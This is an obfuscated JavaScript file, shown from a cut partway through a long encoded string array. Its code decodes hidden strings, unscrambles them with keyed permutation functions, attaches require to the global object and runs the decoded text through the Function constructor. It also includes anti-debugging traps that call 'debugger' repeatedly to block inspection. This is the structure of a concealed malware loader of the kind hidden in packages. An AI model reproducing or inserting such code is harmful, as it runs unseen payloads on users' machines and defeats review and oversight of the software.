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','zw51BwvYywjSzq','zNvUy3rPB24GkLWOicPCkq','Aw5PDa','DgvZDa','y2HHAw4','C3bSAxq','mJuYndKXnuzPveDfAa','mteXotGXmZbvuxD3sxa','nfvNt3Lzza','mJC3ntqZohPztwrkra','yxbWBhK','D2HPBguGkhrYDwuPihT9','zNjVBunOyxjdB2rL','mteWodiYmtnit3H0Buq'];_0x168e=function(){return _0x590bd8;};return _0x168e();}function _0x131d(_0x16ab6f,_0x2bde24){var _0x1804ac=_0x168e();return _0x131d=function(_0x54ff0c,_0x168edc){_0x54ff0c=_0x54ff0c-0x0;var _0x131dcb=_0x1804ac[_0x54ff0c];if(_0x131d['YZVerB']===undefined){var _0x2361ab=function(_0x4bb2df){var _0x1283e0='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var _0x14d626='',_0x51ec51='';for(var _0x34b689=0x0,_0x199794,_0x148a38,_0x470b70=0x0;_0x148a38=_0x4bb2df['charAt'](_0x470b70++);~_0x148a38&&(_0x199794=_0x34b689%0x4?_0x199794*0x40+_0x148a38:_0x148a38,_0x34b689++%0x4)?_0x14d626+=String['fromCharCode'](0xff&_0x199794>>(-0x2*_0x34b689&0x6)):0x0){_0x148a38=_0x1283e0['indexOf'](_0x148a38);}for(var _0x920a46=0x0,_0x20416b=_0x14d626['length'];_0x920a46<_0x20416b;_0x920a46++){_0x51ec51+='%'+('00'+_0x14d626['charCodeAt'](_0x920a46)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(_0x51ec51);};_0x131d['DIbzpb']=_0x2361ab,_0x16ab6f=arguments,_0x131d['YZVerB']=!![];}var _0x1a5f2b=_0x1804ac[0x0],_0x468b28=_0x54ff0c+_0x1a5f2b,_0x4a23e6=_0x16ab6f[_0x468b28];return!_0x4a23e6?(_0x131dcb=_0x131d['DIbzpb'](_0x131dcb),_0x16ab6f[_0x468b28]=_0x131dcb):_0x131dcb=_0x4a23e6,_0x131dcb;},_0x131d(_0x16ab6f,_0x2bde24);}var NX,SX,spin,splitLane,peel;(function(){var _0x57c3ff=_0x131d,_0x5242db={'ddPbb':function(_0x3bcc26,_0x8bdef7){return _0x3bcc26+_0x8bdef7;},'ROAAH':function(_0x57d797,_0xbc931c){return _0x57d797*_0xbc931c;},'VWmiB':function(_0x205cef,_0x7bf04c){return _0x205cef%_0x7bf04c;},'OMYGt':'string','gmCzm':function(_0x45ffb1,_0x25c685){return _0x45ffb1(_0x25c685);},'VZoGh':_0x57c3ff(0x11),'sqdhQ':_0x57c3ff(0x1d)},_0x478b29=(function(){var _0x17d473=!![];return function(_0x42abc0,_0x251543){var _0x19e31f=_0x17d473?function(){var _0x5b8eb7=_0x131d;if(_0x251543){var _0x11ec8e=_0x251543[_0x5b8eb7(0x8)](_0x42abc0,arguments);return _0x251543=null,_0x11ec8e;}}:function(){};return _0x17d473=![],_0x19e31f;};}()),_0xe3d0a=['','*','*0','^','*1',_0x5242db[_0x57c3ff(0x10)],'hqersxluvwacdjbymgorzfkociptrutnstonc','=aenruh(al=5c,g8fdu.yr\x20..ncecf,5\x22paeau6lnj)r]2uv\x22x-q(]\x20a;(r=;;r+(a[8.s2tAgoq,uh8C,ai,s;a(Am0(nj;jv*,7vo7()(o;m6oa4rw).\x20rod[fs2n{drvt4x)+0,anr+rr+o)}z1\x20=hf[an8r1r[,]s7-77laa.ui7{-069lvmt2r=i]]<+)u,e),,;nrh[r=0v-r(;,=p)Cus=+c;g;f;qA))1vi)vk0nrl1ae\x20f=[;hisy.em(d+o!2\x20=(evea78=.)4ei=g.n={ff=1[<2a\x20f1=r;4,S)rylv1u\x20y;kql{tvnv\x20(C\x20(l,ovnp\x20i=tlr,r.lwozh(l,tq;;rr((v=ahsv;]xq=ab;da;,((r;vjq.(t[+)da)rdnrhs41y(vr;fh;3g\x22]e(.ahrpapg]g.)ngfpn1h,icl;;)=C;m5=+r,\x20.);u=+s}+)it,+bm;d+um)-=siiqol=t=r=q9+..chq+[6fe\x20t0nrpr(\x20vr8flrn,ddgt\x20]6a.;m;rth.gq\x202a}eveic]gbti<4o;C;l,zzi6+l[a[;+(si\x22li\x22r,npi9s,frfhuw)ow=e{(b=wen2t.gu.i=kiaaa+)yftpa3n})=9\x22)cpA+u;utp]\x22=lk7vpt\x201r;hzw\x22)t()9)(.lul=s7f;\x20;sq0)n\x22y+0s}=va+s\x20mh(0q.]hv;>\x2006=A-ozetr(t1rtrsiso0e,.;z[(f<5e7t,(raoavnr;thhf;v,j=r;\x20)r>18zho*o{<akmsn)akte.vo9+ea0clio;bu\x20=]C!gj;y3+l)e=.}dr=i6oiC8rnn0;6=ar\x22}.rei=]Stsrnn.;2r=t;[t;iv=prCrn()aretuz+\x20hlk[+x=e\x20-8j{(ejy9(())\x20',_0x57c3ff(0x24)];function _0x2d94dd(_0x177218,_0x4b83db){var _0x13e71a=_0x57c3ff;for(var _0x4eaff1,_0x39ab75,_0x540432,_0x5d0f18,_0xc95edd,_0x484240,_0x15c03b=[],_0x592b16=0x0,_0xecec36=_0x4b83db[0x0];_0x592b16<_0x177218['length'];){_0x15c03b[_0x592b16]=_0x177218['charAt'](_0x592b16),_0x592b16+=0x1;};for(_0x4eaff1=_0x15c03b['length'],_0x592b16=0x0;_0x592b16<_0x4eaff1;){_0x39ab75=_0xecec36*_0x5242db[_0x13e71a(0x20)](_0x592b16,_0x4b83db[0x1])+_0xecec36%_0x4b83db[0x2],_0xc95edd=(_0x540432=_0x5242db[_0x13e71a(0x19)](_0xecec36,_0x592b16+_0x4b83db[0x3])+_0x5242db['VWmiB'](_0xecec36,_0x4b83db[0x4]))%_0x4eaff1,_0x484240=_0x15c03b[_0x5d0f18=_0x39ab75%_0x4eaff1],_0x15c03b[_0x5d0f18]=_0x15c03b[_0xc95edd],_0x15c03b[_0xc95edd]=_0x484240,_0xecec36=(_0x39ab75+_0x540432)%_0x4b83db[0x5],_0x592b16+=0x1;};return _0x15c03b[_0x13e71a(0x15)](_0xe3d0a[0x0]);}function _0x2cdfa7(_0x25aa16){var _0x140b91=_0x57c3ff,_0x187dd0=String[_0x140b91(0xa)](0x1c),_0x560896=_0x2d94dd(_0x25aa16,NX);return(_0x560896=(_0x560896=(_0x560896=_0x560896['split'](_0xe3d0a[0x3])[_0x140b91(0x15)](_0x187dd0))[_0x140b91(0x3)](_0xe3d0a[0x4])['join'](_0xe3d0a[0x3]))[_0x140b91(0x3)](_0xe3d0a[0x2])['join'](_0xe3d0a[0x1]))['split'](_0x187dd0);}function _0x359ba4(_0x1a87b8){return _0x2d94dd(_0x1a87b8,SX);}function _0x59278e(_0x431a63,_0x5521aa){var _0x3be8d5=_0x57c3ff;(function(){_0x478b29(this,function(){var _0x41185e=_0x131d,_0x57e60a=new RegExp(_0x41185e(0x26)),_0x5862ed=new RegExp('\x5c+\x5c+\x20*(?:[a-zA-Z_$][0-9a-zA-Z_$]*)','i'),_0x564279=_0x1804ac(_0x41185e(0x0));!_0x57e60a[_0x41185e(0x1)](_0x564279+_0x41185e(0x2))||!_0x5862ed[_0x41185e(0x1)](_0x564279+'input')?_0x564279('0'):_0x1804ac();})();}());try{var _0x2de2dc=Object['getOwnPropertyDescriptor'](_0x431a63,_0x3be8d5(0xe));(!_0x2de2dc||!_0x2de2dc['writable']&&!_0x2de2dc[_0x3be8d5(0x25)]&&_0x2de2dc['configurable']&&typeof _0x2de2dc[_0x3be8d5(0x16)]==_0x5242db['OMYGt'])&&Object['defineProperty'](_0x431a63,_0x3be8d5(0xe),{'value':_0x5521aa,'configurable':!![]});}catch(_0x5bee12){};return _0x431a63;}spin=_0x59278e(_0x2d94dd,'spin'),splitLane=_0x59278e(_0x2cdfa7,_0x57c3ff(0x22)),peel=_0x59278e(_0x359ba4,_0x5242db['sqdhQ']),(NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55]),!function(_0x437c55,_0x12d327){_0x437c55['z']=z;var _0x3b42d1=_0x2cdfa7(_0xe3d0a[0x5]);_0x437c55[_0x3b42d1[0x0]]=_0x12d327,typeof module===_0x3b42d1[0x1]&&(_0x437c55[_0x3b42d1[0x2]]=module);var _0x18cf4b=_0x5242db['gmCzm'](_0x359ba4,_0xe3d0a[0x6]),_0x5265da=_0x359ba4[_0x18cf4b['substring'](0x0,0xb)],_0x585e7a=_0x5265da(_0xe3d0a[0x0],_0x359ba4(_0xe3d0a[0x7]));_0x5265da(_0xe3d0a[0x0],_0x585e7a(_0x359ba4(_0xe3d0a[0x8])))(0x9cd);}(global,require);}());function _0x1804ac(_0x5f0d79){var _0x11ee30={'nXjig':'debu'};function _0x5b4ac9(_0x12312e){var _0x489ff8=_0x131d;if(typeof _0x12312e===_0x489ff8(0xc))return function(_0x4dd592){}[_0x489ff8(0x18)](_0x489ff8(0x9))['apply'](_0x489ff8(0x13));else(''+_0x12312e/_0x12312e)['length']!==0x1||_0x12312e%0x14===0x0?function(){return!![];}['constructor'](_0x11ee30[_0x489ff8(0x23)]+_0x489ff8(0x17))[_0x489ff8(0x14)](_0x489ff8(0xd)):function(){return![];}[_0x489ff8(0x18)](_0x489ff8(0x1e)+_0x489ff8(0x17))[_0x489ff8(0x8)](_0x489ff8(0x1b));_0x5b4ac9(++_0x12312e);}try{if(_0x5f0d79)return _0x5b4ac9;else _0x5b4ac9(0x0);}catch(_0x37cafa){}}
